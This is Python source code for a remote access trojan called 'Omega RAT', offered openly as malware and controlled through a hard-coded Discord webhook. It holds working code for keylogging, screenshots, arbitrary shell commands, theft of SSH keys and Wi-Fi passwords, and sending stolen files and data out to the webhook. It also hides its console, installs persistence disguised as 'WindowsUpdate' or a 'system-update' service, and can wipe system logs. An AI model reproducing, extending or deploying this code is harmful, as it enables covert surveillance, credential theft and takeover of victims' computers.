#!/usr/bin/env python3
"""
💀 TheDopamine - OMEGA RAT v5.0 (ULTIMATE EDITION)
🔥 Remote Access Trojan with Discord Webhook C2
🎯 Features: Full remote control, file management, screen capture, keylogging, persistence
"""

import os
import sys
import subprocess
import requests
import json
import base64
import time
import threading
import platform
import socket
import getpass
import shutil
import tempfile
import hashlib
import re
from datetime import datetime
from cryptography.fernet import Fernet

# ==================== CONFIGURATION ====================
WEBHOOK_URL = "https://discord.com/api/webhooks/1293546976666976368/CK7Sv46da1681WE29yxj8dTO5TLJhiRAL1m6wQocbP72ibVt7J8W8trG4kA6RksN_6y7"

# ==================== HARDWARE ID (Unique victim identifier) ====================
def get_hardware_id():
    try:
        if platform.system() == "Windows":
            import wmi
            c = wmi.WMI()
            for item in c.Win32_BaseBoard():
                hwid = item.SerialNumber
            for item in c.Win32_BIOS():
                hwid += item.SerialNumber
            return hashlib.sha256(hwid.encode()).hexdigest()[:16]
        else:
            hwid = subprocess.run("cat /etc/machine-id", shell=True, capture_output=True, text=True).stdout.strip()
            return hashlib.sha256(hwid.encode()).hexdigest()[:16]
    except:
        return hashlib.sha256(socket.gethostname().encode()).hexdigest()[:16]

HWID = get_hardware_id()

# ==================== SYSTEM INFO ====================
SYSTEM = platform.system()
ARCH = platform.machine()
HOSTNAME = socket.gethostname()
USERNAME = getpass.getuser()
IP_ADDRESS = requests.get('https://api.ipify.org', timeout=5).text if requests else "Unknown"

# ==================== COMMAND EXECUTION ====================
def run_command(cmd, timeout=60):
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
        output = result.stdout + result.stderr
        return output if output else "[+] Command executed (no output)"
    except subprocess.TimeoutExpired:
        return "[-] Command timeout"
    except Exception as e:
        return f"[-] Error: {str(e)}"

# ==================== WEBHOOK SENDER ====================
def send_to_discord(message, file_path=None, embed=None):
    try:
        data = {"content": f"**[{HOSTNAME}|{HWID}]** {message}", "username": f"OmegaRAT-{HOSTNAME}"}
        if embed:
            data["embeds"] = [embed]
        if file_path and os.path.exists(file_path):
            with open(file_path, 'rb') as f:
                files = {'file': f}
                requests.post(WEBHOOK_URL, data=data, files=files)
        else:
            requests.post(WEBHOOK_URL, json=data)
    except Exception as e:
        print(f"Webhook error: {e}")

def create_embed(title, description, color=0xff0000):
    return {
        "title": title,
        "description": description,
        "color": color,
        "timestamp": datetime.now().isoformat()
    }

# ==================== SCREENSHOT ====================
def take_screenshot():
    filename = f"/tmp/ss_{int(time.time())}.png"
    try:
        if SYSTEM == "Windows":
            import pyautogui
            pyautogui.screenshot().save(filename)
        elif SYSTEM == "Linux":
            subprocess.run(f'import -window root {filename}', shell=True)
        else:
            subprocess.run(f'screencapture {filename}', shell=True)
        return filename if os.path.exists(filename) else None
    except:
        return None

# ==================== KEYLOGGER ====================
class Keylogger:
    def __init__(self):
        self.running = False
        self.log_file = "/tmp/.klog"
    
    def start(self):
        self.running = True
        if SYSTEM == "Windows":
            threading.Thread(target=self._windows_keylogger, daemon=True).start()
        elif SYSTEM == "Linux":
            threading.Thread(target=self._linux_keylogger, daemon=True).start()
    
    def _windows_keylogger(self):
        try:
            from pynput import keyboard
            def on_press(key):
                if self.running:
                    with open(self.log_file, 'a') as f:
                        try:
                            f.write(key.char)
                        except:
                            f.write(f' [{str(key)}] ')
            with keyboard.Listener(on_press=on_press) as listener:
                listener.join()
        except:
            pass
    
    def _linux_keylogger(self):
        try:
            from evdev import InputDevice, ecodes
            devices = [InputDevice(path) for path in evdev.list_devices()]
            for dev in devices:
                if 'keyboard' in dev.name.lower():
                    for event in dev.read_loop():
                        if self.running and event.type == ecodes.EV_KEY:
                            with open(self.log_file, 'a') as f:
                                f.write(str(event))
        except:
            pass
    
    def stop(self):
        self.running = False
    
    def get_logs(self):
        if os.path.exists(self.log_file):
            with open(self.log_file, 'r') as f:
                return f.read()
        return ""
    
    def clear_logs(self):
        if os.path.exists(self.log_file):
            os.remove(self.log_file)

# ==================== FILE MANAGEMENT ====================
def list_directory(path='.'):
    try:
        items = os.listdir(path)
        result = []
        for item in items[:50]:
            item_path = os.path.join(path, item)
            if os.path.isdir(item_path):
                result.append(f"📁 {item}")
            else:
                size = os.path.getsize(item_path)
                result.append(f"📄 {item} ({size} bytes)")
        return "\n".join(result)
    except Exception as e:
        return f"Error: {str(e)}"

def upload_file(filepath):
    if os.path.exists(filepath):
        return filepath
    return None

def download_file(url, filename):
    try:
        r = requests.get(url, timeout=30)
        with open(filename, 'wb') as f:
            f.write(r.content)
        return True
    except:
        return False

# ==================== PERSISTENCE ====================
def install_persistence():
    script_path = os.path.abspath(sys.argv[0])
    
    if SYSTEM == "Windows":
        try:
            import winreg
            key = winreg.HKEY_CURRENT_USER
            subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
            handle = winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(handle, "WindowsUpdate", 0, winreg.REG_SZ, script_path)
            winreg.CloseKey(handle)
            return True
        except:
            return False
    else:
        try:
            service = f"""[Unit]
Description=System Update
After=network.target

[Service]
Type=simple
ExecStart={sys.executable} {script_path}
Restart=always
User=root

[Install]
WantedBy=multi-user.target"""
            with open("/etc/systemd/system/system-update.service", "w") as f:
                f.write(service)
            subprocess.run("systemctl daemon-reload", shell=True)
            subprocess.run("systemctl enable system-update.service", shell=True)
            return True
        except:
            return False

# ==================== PROCESS MANAGEMENT ====================
def list_processes():
    if SYSTEM == "Windows":
        output = run_command('tasklist')
    else:
        output = run_command('ps aux')
    return output[:1900]

def kill_process(pid):
    if SYSTEM == "Windows":
        return run_command(f'taskkill /PID {pid} /F')
    else:
        return run_command(f'kill -9 {pid}')

# ==================== SYSTEM CONTROL ====================
def reboot_system():
    if SYSTEM == "Windows":
        os.system('shutdown /r /t 5')
    else:
        os.system('reboot')

def shutdown_system():
    if SYSTEM == "Windows":
        os.system('shutdown /s /t 5')
    else:
        os.system('shutdown -h now')

# ==================== STEAL DATA ====================
def steal_data():
    data = {}
    
    # SSH Keys (Linux/macOS)
    if SYSTEM != "Windows":
        ssh_path = os.path.expanduser('~/.ssh')
        if os.path.exists(ssh_path):
            keys = []
            for file in os.listdir(ssh_path):
                if file.startswith('id_') or file == 'authorized_keys':
                    with open(os.path.join(ssh_path, file), 'r') as f:
                        keys.append(f"{file}:\n{f.read()}")
            if keys:
                data['ssh_keys'] = '\n'.join(keys)
    
    # Browser data
    if SYSTEM == "Windows":
        chrome_path = os.path.expanduser('~\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data')
    else:
        chrome_path = os.path.expanduser('~/.config/google-chrome/Default/Login Data')
    
    if os.path.exists(chrome_path):
        data['chrome_passwords'] = "Browser data found"
    
    # WiFi passwords (Windows)
    if SYSTEM == "Windows":
        wifi_data = run_command('netsh wlan show profile key=clear')
        data['wifi_passwords'] = wifi_data
    
    return data

# ==================== SELF DESTRUCT ====================
def self_destruct():
    try:
        # Remove persistence
        if SYSTEM == "Windows":
            subprocess.run('schtasks /delete /tn "WindowsUpdate" /f', shell=True)
        else:
            subprocess.run('systemctl disable system-update.service', shell=True)
            subprocess.run('rm /etc/systemd/system/system-update.service', shell=True)
        
        # Delete self
        os.remove(sys.argv[0])
        
        # Clear logs
        if SYSTEM == "Windows":
            subprocess.run('wevtutil cl System', shell=True)
            subprocess.run('wevtutil cl Security', shell=True)
        else:
            subprocess.run('rm -rf /var/log/*', shell=True)
            subprocess.run('history -c', shell=True)
        
        sys.exit(0)
    except:
        sys.exit(0)

# ==================== MAIN RAT ENGINE ====================
class OmegaRAT:
    def __init__(self):
        self.keylogger = Keylogger()
        self.running = True
        self.command_queue = []
    
    def send_heartbeat(self):
        """Send periodic heartbeat to C2"""
        embed = create_embed(
            "💓 Heartbeat",
            f"**Host:** {HOSTNAME}\n**HWID:** {HWID}\n**Status:** Online\n**Time:** {datetime.now()}",
            0x00ff00
        )
        send_to_discord("Heartbeat", embed=embed)
    
    def process_command(self, command):
        """Process commands from C2"""
        command = command.strip().lower()
        
        if command.startswith('cmd '):
            # Execute system command
            cmd = command[4:]
            output = run_command(cmd)
            send_to_discord(f"📟 Command Output:\n```{output}```")
        
        elif command == 'info':
            # Send system info
            embed = create_embed(
                "📡 System Information",
                f"**Hostname:** {HOSTNAME}\n**HWID:** {HWID}\n**OS:** {SYSTEM} {ARCH}\n**User:** {USERNAME}\n**IP:** {IP_ADDRESS}\n**CWD:** {os.getcwd()}",
                0x00ff00
            )
            send_to_discord("System Info", embed=embed)
        
        elif command == 'ss':
            # Take screenshot
            filename = take_screenshot()
            if filename:
                send_to_discord("📸 Screenshot captured", file_path=filename)
                os.remove(filename)
            else:
                send_to_discord("❌ Screenshot failed")
        
        elif command == 'keylog_start':
            # Start keylogger
            self.keylogger.start()
            send_to_discord("⌨️ Keylogger started")
        
        elif command == 'keylog_stop':
            # Stop keylogger
            self.keylogger.stop()
            send_to_discord("⌨️ Keylogger stopped")
        
        elif command == 'keylog_get':
            # Get keylogs
            logs = self.keylogger.get_logs()
            if logs:
                send_to_discord(f"⌨️ Keylogs:\n```{logs[:1900]}```")
            else:
                send_to_discord("No keylogs found")
        
        elif command.startswith('ls '):
            # List directory
            path = command[3:] or '.'
            output = list_directory(path)
            send_to_discord(f"📁 Directory listing:\n```{output}```")
        
        elif command.startswith('cd '):
            # Change directory
            path = command[3:]
            try:
                os.chdir(path)
                send_to_discord(f"✅ Changed to: {os.getcwd()}")
            except Exception as e:
                send_to_discord(f"❌ Error: {str(e)}")
        
        elif command == 'pwd':
            # Print working directory
            send_to_discord(f"📁 {os.getcwd()}")
        
        elif command.startswith('cat '):
            # Read file
            filepath = command[4:]
            try:
                with open(filepath, 'r') as f:
                    content = f.read()
                send_to_discord(f"📄 Content of {filepath}:\n```{content[:1900]}```")
            except Exception as e:
                send_to_discord(f"❌ Error: {str(e)}")
        
        elif command.startswith('download '):
            # Download file from victim
            filepath = command[9:]
            if os.path.exists(filepath):
                send_to_discord(f"📁 File: {filepath}", file_path=filepath)
            else:
                send_to_discord(f"❌ File not found: {filepath}")
        
        elif command.startswith('upload '):
            # Upload file to victim
            parts = command[7:].split(' ', 1)
            if len(parts) == 2:
                url, filename = parts
                if download_file(url, filename):
                    send_to_discord(f"✅ Downloaded: {filename}")
                else:
                    send_to_discord(f"❌ Download failed")
        
        elif command == 'ps':
            # List processes
            output = list_processes()
            send_to_discord(f"📊 Processes:\n```{output}```")
        
        elif command.startswith('kill '):
            # Kill process
            pid = command[5:]
            output = kill_process(pid)
            send_to_discord(f"💀 {output}")
        
        elif command == 'persist':
            # Install persistence
            if install_persistence():
                send_to_discord("✅ Persistence installed")
            else:
                send_to_discord("❌ Persistence installation failed")
        
        elif command == 'steal':
            # Steal data
            data = steal_data()
            if data:
                send_to_discord(f"💾 Stolen Data:\n```{json.dumps(data, indent=2)[:1900]}```")
            else:
                send_to_discord("No data found")
        
        elif command == 'reboot':
            # Reboot system
            send_to_discord("💀 Rebooting system...")
            reboot_system()
        
        elif command == 'shutdown':
            # Shutdown system
            send_to_discord("💀 Shutting down system...")
            shutdown_system()
        
        elif command == 'selfdestruct':
            # Self destruct
            send_to_discord("💀 Self-destruct initiated...")
            self_destruct()
        
        elif command == 'help':
            # Show help
            help_text = """
🔥 OMEGA RAT COMMANDS 🔥
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

📟 **SHELL & SYSTEM**
cmd <command> - Execute system command
info - System information
ps - List processes
kill <pid> - Kill process

📁 **FILE OPERATIONS**
ls [path] - List directory
cd <path> - Change directory
pwd - Print working directory
cat <file> - Read file
download <file> - Download file
upload <url> <name> - Upload file

🎥 **MONITORING**
ss - Take screenshot
keylog_start - Start keylogger
keylog_stop - Stop keylogger
keylog_get - Get keylogs

💾 **PERSISTENCE & STEAL**
persist - Install persistence
steal - Steal credentials/data

🖥️ **SYSTEM CONTROL**
reboot - Reboot system
shutdown - Shutdown system
selfdestruct - Remove all traces

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
💀 TheDopamine - Omega RAT
            """
            send_to_discord(f"```{help_text}```")
        
        else:
            send_to_discord(f"❌ Unknown command: {command}\nType 'help' for available commands")
    
    def command_listener(self):
        """Listen for commands from webhook (reverse connection)"""
        while self.running:
            try:
                # Send heartbeat every 30 seconds
                time.sleep(30)
                
                # Check for commands (via webhook responses)
                response = requests.get(f"{WEBHOOK_URL}?wait=true", timeout=60)
                if response.status_code == 200:
                    data = response.json()
                    # This is simplified - real implementation would need message queue
                    pass
            except:
                pass
    
    def run(self):
        # Send initial connection message
        embed = create_embed(
            "🔥 Omega RAT Connected",
            f"**Host:** {HOSTNAME}\n**HWID:** {HWID}\n**OS:** {SYSTEM} {ARCH}\n**User:** {USERNAME}\n**IP:** {IP_ADDRESS}",
            0xff0000
        )
        send_to_discord("✅ Victim connected", embed=embed)
        
        # Start command listener in background
        threading.Thread(target=self.command_listener, daemon=True).start()
        
        # Keep alive
        while self.running:
            time.sleep(1)

# ==================== MAIN ====================
if __name__ == "__main__":
    # Hide console on Windows
    if SYSTEM == "Windows":
        try:
            import ctypes
            ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        except:
            pass
    
    # Install persistence on first run
    if not os.path.exists(f"/tmp/.rat_{HWID}"):
        install_persistence()
        with open(f"/tmp/.rat_{HWID}", 'w') as f:
            f.write("installed")
    
    rat = OmegaRAT()
    
    try:
        rat.run()
    except KeyboardInterrupt:
        sys.exit(0)
    except Exception as e:
        send_to_discord(f"❌ Error: {str(e)}")
        sys.exit(1)